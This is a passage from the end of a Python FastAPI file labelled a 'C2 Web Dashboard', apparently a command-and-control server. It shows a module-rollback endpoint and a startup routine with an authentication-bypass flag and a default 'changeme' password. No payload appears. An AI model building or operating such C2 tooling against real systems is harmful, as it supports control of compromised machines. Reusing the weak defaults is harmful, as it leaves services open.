async def marketplace_rollback(request: Request, user: str = Depends(get_current_user)):
    """Rollback module to previous version."""
    data = await request.json()
    name = data.get("name")

    if not name:
        return JSONResponse({"success": False, "error": "name required"}, status_code=400)

    try:
        from agent.modules import AutoRollback
        rollback = AutoRollback()
        success = rollback.rollback(name)
        return JSONResponse({"success": success, "module": name})
    except Exception as e:
        return JSONResponse({"success": False, "error": str(e)}, status_code=500)


# ==================== MAIN ====================
def main():
    import argparse
    import uvicorn

    parser = argparse.ArgumentParser(description="C2 Web Dashboard")
    parser.add_argument("--host", default=DASHBOARD_HOST)
    parser.add_argument("--port", type=int, default=DASHBOARD_PORT)
    parser.add_argument("--no-auth", action="store_true", help="Disable auth (dev only)")
    args = parser.parse_args()

    if args.no_auth:
        async def no_auth():
            return "dev"
        app.dependency_overrides[get_current_user] = no_auth
        app.dependency_overrides[get_current_user_ws] = no_auth

    print(f"[+] Starting C2 Dashboard on http://{args.host}:{args.port}")
    print(f"[+] Default login: admin / {os.environ.get('DASHBOARD_PASSWORD', 'changeme')}")
    print(f"[+] Set DASHBOARD_PASSWORD env var to change password")

    uvicorn.run(app, host=args.host, port=args.port, log_level="info")


if __name__ == "__main__":
    main()
